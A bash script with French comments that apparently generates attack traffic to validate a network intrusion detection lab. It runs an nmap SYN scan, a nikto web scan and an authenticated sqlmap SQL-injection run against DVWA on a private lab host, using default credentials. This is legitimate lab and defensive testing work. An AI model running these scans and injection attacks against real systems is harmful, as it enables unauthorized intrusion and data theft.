#!/bin/bash
# Scenarios de validation NIDS TP1 - a lancer depuis Kali (192.168.10.10), NAT coupee pendant les tests
LOG=/home/kali/registre_tests.log
T=192.168.10.20
ts(){ date '+%Y-%m-%d %H:%M:%S %Z'; }
echo "== Debut campagne $(ts)" > $LOG
echo kali | sudo -S nmcli device disconnect eth0 >/dev/null 2>&1
echo "NAT eth0 deconnectee : $(ip -br a show eth0 | tr -s ' ')" >> $LOG
sleep 20
# --- S1 ---
echo "[S1] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: sudo nmap -sS -sV -p 1-1000 $T" >> $LOG
echo kali | sudo -S nmap -sS -sV -p 1-1000 $T >> $LOG 2>&1
echo "[S1] FIN $(ts) epoch=$(date +%s)" >> $LOG
sleep 45
# --- S2 ---
echo "[S2] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: nikto -h http://$T/dvwa/" >> $LOG
timeout 900 nikto -h http://$T/dvwa/ -maxtime 600s >> $LOG 2>&1
echo "[S2] FIN $(ts) epoch=$(date +%s)" >> $LOG
sleep 45
# --- S3 ---
rm -f /tmp/cj; TOK=$(curl -s -c /tmp/cj http://$T/dvwa/login.php | grep -o "user_token' value='[a-f0-9]*" | sed "s/.*value='//")
curl -s -b /tmp/cj -c /tmp/cj -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$TOK" http://$T/dvwa/login.php
SID=$(grep PHPSESSID /tmp/cj | awk '{print $7}')
echo "[S3] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: sqlmap -u \"http://$T/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit\" --batch --cookie=\"PHPSESSID=<session>; security=low\"" >> $LOG
timeout 900 sqlmap -u "http://$T/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" --batch --cookie="PHPSESSID=$SID; security=low" >> $LOG 2>&1
echo "[S3] FIN $(ts) epoch=$(date +%s)" >> $LOG
echo kali | sudo -S nmcli device connect eth0 >/dev/null 2>&1
echo "== Fin campagne $(ts) - NAT reconnectee" >> $LOG
echo DONE >> $LOG
